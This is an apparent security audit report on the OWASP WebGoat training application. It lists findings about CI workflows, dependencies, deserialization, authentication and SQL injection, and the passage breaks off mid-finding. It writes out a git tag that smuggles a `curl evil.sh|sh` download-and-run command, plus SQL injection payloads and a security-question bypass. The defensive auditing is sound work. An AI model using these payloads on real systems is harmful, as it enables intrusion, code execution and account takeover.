
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-829
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are referenced by mutable tags/branches rather than immutable commit SHAs. If any of these repositories (especially third-party ones like `pre-commit-ci/lite-action` or `pre-commit/action`) is compromised or its tag is force-moved, arbitrary attacker-controlled code will execute in CI on every build. Because this workflow also runs on `push` to `main` with the default `GITHUB_TOKEN`, a compromised action could exfiltrate the token, tamper with build artifacts, or poison the repository content. Pin actions to full-length commit SHAs (e.g. `actions/checkout@<sha>`).

### [LOW] Workflow does not declare explicit `permissions`, inheriting default token permissions
- **File**: `.github/workflows/build.yml:13-47`
- **CWE**: CWE-250
- **Evidence**:
```yaml
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: Neither the workflow nor any job sets a top-level `permissions:` block, so jobs run with the repository's default `GITHUB_TOKEN` permissions. If the repository (or org) default is set to read/write, a compromised dependency or injected build step running on `push` to `main` could use the token to push commits, modify workflow files, or create releases. Add an explicit minimal block (e.g. `permissions: contents: read`) at the workflow level.

### [LOW] Untrusted pull-request code executes local composite action from the PR checkout
- **File**: `.github/workflows/build.yml:25,43`
- **CWE**: CWE-20
- **Evidence**:
```yaml
-   name: Setup Java
    uses: ./.github/actions/java-setup
```
- **Explanation**: The `pull_request` trigger checks out the PR's merge commit, so `./.github/actions/java-setup` is resolved from the (potentially attacker-modified) pull request tree. A malicious PR can replace this composite action with arbitrary steps that execute on the CI runner. Impact is limited because `pull_request` events receive a read-only token and no secrets, but any code run here executes with full runner access (network egress, build environment), which can be abused to tamper with published build artifacts or attack internal services reachable from the runner. If the action is meant to be trusted, it should be referenced from a protected ref (e.g. `./.github/...` only on `push`, or a remote action pinned by SHA).

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run:` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref_name }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The workflow triggers on any push of a tag matching `v*` (line 5), and `${{ github.ref_name }}` is interpolated directly into a `bash` script. Git ref names may legally contain shell metacharacters such as `$`, backticks, `;`, `|`, `&&`, `>` (they are only forbidden from containing space, `~`, `^`, `:`, `?`, `*`, `[`, `..`, etc.). A user with permission to create tags (or an attacker who compromised such an account, or gained tag-push rights via a compromised dependency/maintainer token) can push a tag like `v1``$(curl -sSL evil.sh|sh)`. The injected command executes in the runner with the job's `contents: write` permissions and access to `secrets.GITHUB_TOKEN` (implicitly available to every step), allowing the attacker to exfiltrate the token, push malicious code, or tamper with the release. The value flows on into a second injection sink at line 30 (`mvn ... -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`) and into the `commit_message`/`title` of third-party actions (lines 117, 124). The correct fix is to pass the value through an environment variable (`env: REF_NAME: ${{ github.ref_name }}`) instead of direct interpolation.

### [MEDIUM] Third-party and first-party actions pinned to mutable tags (supply-chain risk) with write permissions and secrets exposed
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: All external actions (`softprops/action-gh-release@v3` line 37, `docker/setup-qemu-action@v4.2.0` line 47, `docker/setup-buildx-action@v4` line 52, `docker/login-action@v4.7.0` line 55, `docker/build-push-action@v7.3.0` lines 61 and 74, `devops-infra/action-commit-push@v1.5.0` line 113, `devops-infra/action-pull-request@v1.4.0` line 121) are referenced by mutable version tags rather than commit SHAs. If any of these upstream repositories (several are third-party, not GitHub-owned) is compromised or a tag is force-moved, malicious code runs in this workflow with `contents: write` / `pull-requests: write` permissions, the `GITHUB_TOKEN`, and the `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` secrets — enabling theft of the Docker Hub credentials (which can push arbitrary images to the widely-used `webgoat/webgoat` image, a severe supply-chain compromise of downstream users) and tampering with the repository. Pin actions to full commit SHAs (with version in a comment) to mitigate.

## Dockerfile

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:2`
- **CWE**: CWE-494
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is pinned only to a mutable tag (`25-jdk-noble`), not to an immutable digest (`@sha256:...`). The tag can be silently repointed upstream, so a subsequent build may pull different, potentially compromised or altered image content than the one originally reviewed — a software supply-chain integrity issue (no cryptographic verification of the image contents at build time). Impact is limited because the image is pulled over an authenticated registry channel, hence LOW; pinning by digest would make builds reproducible and tamper-evident.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (known deserialization RCEs)
- **File**: `pom.xml:112` (and dependency declaration at `pom.xml:333-336`)
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 (released 2013) is affected by a long series of publicly documented deserialization vulnerabilities, including remote code execution flaws such as CVE-2021-29505, CVE-2021-39139 through CVE-2021-39154, CVE-2020-26258 and CVE-2020-26259. All of these were fixed in XStream 1.4.18+ (with further hardening in later releases); version 1.4.5 predates every security framework XStream introduced (the security framework / type permission whitelist did not exist until 1.4.7 and was enabled by default only in 1.4.18). Any lesson endpoint or code path in the application that unmarshals user-supplied XML with this library allows an attacker to instantiate arbitrary gadget classes and achieve remote code execution on the server. Even though the library is bundled intentionally for a lesson, shipping it as a compile-scope runtime dependency of the application makes the exploitable gadget classpath available to the whole web application.

### [MEDIUM] Vulnerable dependency version pinned: Commons-Collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **CWE note**: property is defined here and consumed by the build (submodules); the pinned version is the canonical unsafe artifact
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons-Collections 3.2.1 is the well-known source of the `InvokerTransformer`/`Transformer` deserialization gadget chain (CVE-2015-6420 / the " ysoserial CommonsCollections" payloads) used in countless Java RCE exploits. Any code path in the application that deserializes attacker-controlled Java objects while this library is on the classpath can be turned into arbitrary code execution. Version 3.2.2 specifically fixed the unsafe `InvokerTransformer` serialization; the project pins 3.2.1 instead of 3.2.2 or the maintained `commons-collections4`. If the property is only referenced by an intentionally vulnerable lesson module, its scope should be restricted to that module rather than pinned project-wide.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs logic (including command execution) inside `readObject()`, which runs automatically whenever an attacker-supplied serialized `VulnerableTaskHolder` is deserialized. An attacker who can control a serialized object (e.g., via a cookie, session data, or an endpoint that accepts Java-serialized input) crafts a payload with `taskAction = "ping <host/args>"` or `"sleep <n>"` (kept under 22 characters) and a `requestedExecutionTime` within the last 10 minutes to pass the freshness check. Upon deserialization, `Runtime.getRuntime().exec(taskAction)` executes the attacker-chosen command on the server, and its output is written to the logs — enabling remote code execution / command injection through the deserialization entry point. The `startsWith("sleep"/"ping")` guard is not a security control: `Runtime.exec` splits the string into tokens, so arguments such as a target host or sleep duration are fully attacker-controlled, making this a deserialization gadget that executes OS commands with the privileges of the application.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are stored and verified as raw plaintext. Any read access to the user store (database dump, backup, SQL injection elsewhere, log leakage) immediately compromises every user credential, and the same plaintext passwords are likely reused by users on other systems. Spring Security explicitly marks this encoder as deprecated and for legacy use only. A real encoder such as `BCryptPasswordEncoder` or `DelegatingPasswordEncoder` should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled site-wide, any state-changing authenticated request (lesson submissions, profile/registration actions, admin operations under `/service/admin/**`, etc.) can be triggered cross-origin by an attacker page the victim visits while logged in, since the browser automatically attaches the `JSESSIONID` cookie. The attacker only needs to know the endpoint URL and parameters. CSRF protection should remain enabled (or be replaced with an explicit, documented token/Origin-check mechanism for the few endpoints that need it).

### [MEDIUM] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all default Spring Security response headers: `X-Frame-Options`/`frame-ancestors` (clickjacking protection), `X-Content-Type-Options: nosniff` (MIME sniffing, relevant for user-supplied content served by lesson endpoints), `XSS` protection, and HSTS. This makes the application susceptible to clickjacking (framing of authenticated pages to trick users into actions) and content-sniffing attacks. Notably, WebGoat contains intentionally vulnerable lesson endpoints; disabling browser-level defenses amplifies the real-world impact of any lesson-level XSS by removing CSP as a compensating control.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16 (Misconfiguration) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
.requestMatchers(
        "/favicon.ico",
        "/css/**",
        ...
        "/actuator/**")
    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is permitted to unauthenticated users. Depending on which actuator endpoints are enabled, this can leak sensitive information (`/actuator/env` with configuration properties and secrets, `/actuator/heapdump` containing in-memory data including session/credential material, `/actuator/beans`, `/actuator/mappings` revealing all routes) and, if writable endpoints like `/actuator/restart` or `/actuator/env` POST are enabled, allow remote configuration manipulation. Actuator endpoints should require authentication (e.g., a dedicated admin role) rather than being blanket-permitted.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can send emails to arbitrary recipients (mass assignment)
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The `Email` object is bound directly from the attacker-controlled request body and persisted without any validation or authorization. The authenticated caller can set `recipient` to any other user's username and `sender` to any value, injecting emails into other users' mailboxes and impersonating arbitrary senders. Since several lessons use the mailbox to deliver security-sensitive content (e.g., tokens, password-reset style mails), an attacker can forge mails to phish or deceive other users of the instance. Only `time` is protected; every other field (recipient, sender, contents, read flag) is fully attacker-controlled.

### [HIGH] Broken access control: unauthenticated per-user scoping missing on delete, wipes all users' mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: Unlike the `GET /mail` and `GET /mail/count` endpoints, which scope queries to the authenticated user, `DELETE /mail` calls `mailboxRepository.deleteAll()` with no user scoping and no authorization check. Any authenticated (or, depending on the security configuration for this path, even anonymous) user can delete the mailboxes of every user in the system, destroying lesson state and emails of all other users — a denial-of-service and integrity failure. The endpoint should delete only `mailboxRepository.deleteByRecipient(currentUser)`.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. `addUser()` accepts an arbitrary `username` string with no validation or sanitization before it reaches this query. An attacker registering a username such as `foo" authorization dba; DROP SCHEMA x;--` (or any payload closing the quoted identifier) can inject arbitrary SQL into the statement, since `execute()` allows multiple statements/multi-statement injection depending on the driver. Impact includes destruction or manipulation of per-user lesson schemas and, depending on the DB (HSQLDB `authorization dba` context), privilege escalation. The value should be validated against a strict allowlist (e.g., `^[a-zA-Z0-9_]+$`) or bound as a parameter where the DDL permits it.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-100`
- **CWE**: CWE-256
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The Javadoc explicitly states passwords are persisted as-is because the application uses `NoOpPasswordEncoder`. Any read access to the user repository/database (SQL injection elsewhere, backup leakage, DB compromise) yields all credentials in cleartext, and the same password may be reused by users on other systems. Passwords must be hashed with an adaptive salted hash (BCrypt/Argon2/PBKDF2) via `DelegatingPasswordEncoder`/`BCryptPasswordEncoder`.

### [HIGH] Account takeover via user overwrite in addUser
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:44-47`
- **CWE**: CWE-284
- **Evidence**:
```java
    var userAlreadyExists = userRepository.existsByUsername(username);
    var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: `addUser()` does not reject registration when the username already exists — it unconditionally calls `userRepository.save(new WebGoatUser(username, password))`, which overwrites the existing account's password (and, with a fresh entity, potentially its role). An attacker who registers with a victim's existing username (e.g., an admin account) resets that account's password without knowing the current one and gains full control. The existence check is only used to skip tracker/lesson creation, not to block the overwrite. The method should throw/reject when `userAlreadyExists` is true.

### [MEDIUM] Password reset without authorization/identity verification
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-100`
- **CWE**: CWE-620
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: `resetPassword()` accepts an arbitrary target `username` and an arbitrary new password and applies it immediately, with no verification of the requester's identity or authorization (no token, no current-password check, no ownership check, no role check within the service). If this method is reachable from a controller without an explicit admin-only guard, any authenticated (or unauthenticated) user can reset any other user's password, including administrators, leading to complete account takeover. A safe implementation must enforce ownership or an authorization decision (e.g., `@PreAuthorize`) and/or a verified reset token.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing-key short-circuit in security-question verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The answer checks are only enforced *when the expected parameter names are present*. The only size constraint is that the map must contain exactly 2 entries (line 59). An attacker who knows the target user ID can submit the account-recovery request with two arbitrary parameter names — e.g. `secQuestion2=x&secQuestion3=y` — and the map passes the size check, both `containsKey` guards evaluate to `false`, both answer checks are skipped, and `verifyAccount` returns `true`. This bypasses the security-question challenge entirely, allowing full account takeover (password reset / account access) without knowing any secret answers.

### [MEDIUM] User-supplied userId is never validated against the verification store
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }
```
- **Explanation**: The `userId` argument is accepted but never used: all lookups hardcode the static `verifyUserId` (`secQuestionStore.get(verifyUserId)`), and the answers checked are always those of user `1223445`. There is no authorization binding between the identity being verified and the caller's session. Any unauthenticated client can drive this verification flow for an arbitrary account identifier, and combined with the missing-key flaw above, verification succeeds for any user regardless of whose questions are being answered — a broken access-control weakness enabling horizontal account takeover.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query (string-concatenated PreparedStatement)
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
    ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` object is used, the SQL string is built by concatenating raw user-controlled request parameters (`username_login`, `password_login`) before it is compiled, so the statement provides no parameterization and the input is injected directly into the query. The `username_login` check at line 39 (`!"Larry".equals(username_login)`) only enforces that the username literally equals `Larry`; the `password_login` value is never sanitized. An attacker can log in as Larry without knowing the password by submitting `username_login=Larry` and `password_login=' OR '1'='1' -- ` (or simply `' OR '1'='1`), producing:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`

  The `OR '1'='1'` condition makes the WHERE clause true for every row, so `resultSet.next()` succeeds and the endpoint returns the challenge flag (`flags.getFlag(5)`) to an unauthenticated attacker — a complete authentication bypass. The same injection point also enables blind SQL injection (e.g., boolean-based or time-based extraction of other data in the `challenge_users` table or, depending on driver capabilities, stacked queries). The fix is to use a true parameterized statement: `select password from challenge_users where userid = ? and password = ?` with `statement.setString(1, username_login)` / `setString(2, password_login)` (and ideally store salted password hashes rather than plaintext).

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation uses weak small public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:39-45`
- **CWE**: CWE-326
- **Evidence**:
```java
KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
keyPairGenerator.initialize(kpgSpec);
// keyPairGenerator.initialize(2048);
return keyPairGenerator.generateKeyPair();
```
- **Explanation**: The key pair generator randomly selects the RSA public exponent from `FERMAT_PRIMES`, which includes the cryptographically weak values 3, 5, 17 and 257 instead of the standard 65537. Small public exponents combined with deterministic PKCS#1 v1.5 padding (the signatures here are produced/verified with `SHA256withRSA`, i.e. RSASSA-PKCS1-v1_5) are a well-known crypto-misuse pattern: they enable simplified mathematical attacks on signatures (e.g. the Bleichenbacher e=3 forgery technique against implementations that do not perform full padding validation, and cube-root-style forgery) and reduce the security margin of every key produced by this utility. Any consumer of `generateKeyPair()` that relies on these keys for authentication gets keys whose signatures are materially easier to forge than with a proper exponent. The fix is to always use the default/standard exponent (`keyPairGenerator.initialize(2048)`, which the code itself notes in the commented-out line) or pin `F4` (65537).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of weak hash algorithm MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a cryptographically broken hash function (practical collision and fast brute-force attacks). Any system that hashes credentials or secrets with MD5, as done here, allows an attacker to recover the preimage quickly: the MD5 hashes of small passwords/secrets can be cracked with rainbow tables or GPU brute-forcing in seconds. Even in this lesson context, the pattern it teaches (hashing secrets with a fast, unsalted digest instead of a password-hashing scheme such as bcrypt/Argon2) is the weakness an attacker exploits against real deployments.

### [LOW] Insecure random number generator used to pick secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable if the seed can be inferred (e.g., from observed outputs and knowledge of the seed time). The same flaw is repeated at line 55. Any security-relevant value selected with `Random` can be predicted by an attacker, so `SecureRandom` must be used. In this specific case the impact is limited because the selection space is only five hardcoded values, hence LOW severity, but the pattern is a concrete insecure-randomness weakness.

_No other vulnerabilities found._ (Note: the hardcoded `SECRETS` values at line 28 are intentional lesson material for this OWASP WebGoat training exercise and the endpoints require an authenticated session, so they are not reported as an exploitable secret-storage flaw.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Private key material disclosed to the client over an HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor) / CWE-321 (Use of Hard-coded Cryptographic Key — variant: server-side private key exported to client)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The endpoint generates an RSA key pair server-side and then returns the full private key in PEM format in the HTTP response body. Private key material should never leave the server (or, if user-owned, should be generated client-side and never transmitted). Because `@RequestMapping` is used without a method restriction, the key is retrievable with a plain GET request. Any actor who can obtain a victim's session (e.g., via a leaked session cookie, XSS, or a shared/proxied session) can fetch the victim's private key with a single unauthenticated-to-the-endpoint GET, and the key is additionally cached in the session so it remains retrievable for the whole session lifetime. In a production system this pattern would constitute direct theft of signing credentials; even here it trains an insecure design (server-held private keys handed to clients) and the key is stored in the HTTP session (`setAttribute("keyPair", keyPair)`), enlarging the impact of any session serialization/leak issue. Note: this file is part of the intentionally vulnerable WebGoat training application, so the exposure is by design for the lesson — but it is a genuine cryptographic weakness if this code pattern is reused outside the exercise.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe deserialization of user-controlled data leading to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint deserializes an attacker-controlled, base64-decoded request parameter directly with `ObjectInputStream.readObject()` without any type allow-listing, object-input filtering (`ObjectInputFilter`), or integrity check (e.g., signature). The type check `o instanceof VulnerableTaskHolder` occurs *after* `readObject()` has completed, so it provides no protection: during deserialization, the `readObject()` of the `VulnerableTaskHolder` gadget class (imported from `org.dummy.insecure.framework`) executes arbitrary commands embedded in the serialized stream. An attacker can craft a serialized `VulnerableTaskHolder` payload (base64-encoded, with URL-safe characters converted as the code does) and POST it to `/InsecureDeserialization/task`, achieving arbitrary command execution on the server with the application's privileges — full remote code execution. Note that the delay-based check (3000–7000 ms) only gates the "lesson success" result and does not prevent the payload from executing; the command has already run by the time the timing is measured. The correct fix is to never deserialize untrusted input, or to apply a strict deserialization filter and authenticate/integrity-protect any serialized tokens.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers generated with non-cryptographic randomness and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a monotonically incrementing counter (`++id`) seeded with a single `java.util.Random` value plus the current epoch millisecond. `java.util.Random` is not cryptographically secure, and the sequential counter makes IDs trivially guessable: an attacker who obtains one valid session ID (e.g., their own) can derive neighboring valid IDs by incrementing the counter and brute-forcing the small timestamp window. Since the session store is a shared application-scoped queue (line 24), presenting a guessed ID that exists in the queue at line 40-44 authenticates the attacker as the victim — full session hijacking. Session identifiers must be generated with a CSPRNG (e.g., `SecureRandom`) with sufficient entropy.

### [HIGH] Authentication granted without credentials via probabilistic auto-login
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:50-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
authorizedUserAutoLogin();

return authentication;
}

protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
```
- **Explanation**: When a request arrives with an empty or unrecognized session ID, the provider calls `authorizedUserAutoLogin()`, which with 25% probability (`pr >= 0.75` fails the `< 0.75` predicate) creates a new session, marks it `authenticated(true)` without any credential verification, and stores it in the shared session queue. An attacker can simply send repeated unauthenticated requests until the probabilistic branch fires, obtaining an authenticated session — effectively bypassing authentication entirely. Additionally, the newly authenticated session ID is placed into the global queue where it can be hit by the `sessions.contains(...)` check from any other client.

### [MEDIUM] Session fixation / shared global session store allows authentication with any known session ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: The provider trusts any session ID string supplied by the client as long as it is present in the application-wide `sessions` queue. There is no binding between a session ID and a specific client (no per-user association, no IP/UA validation, no rotation on login). An attacker who learns or guesses any active session ID (made feasible by the predictable generator above) can present it and be authenticated as that session's owner. The queue is also capped at 50 entries with FIFO eviction (lines 63-68), shrinking the ID space an attacker needs to search.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – editing another user's profile without authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285 (Improper Authorization)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
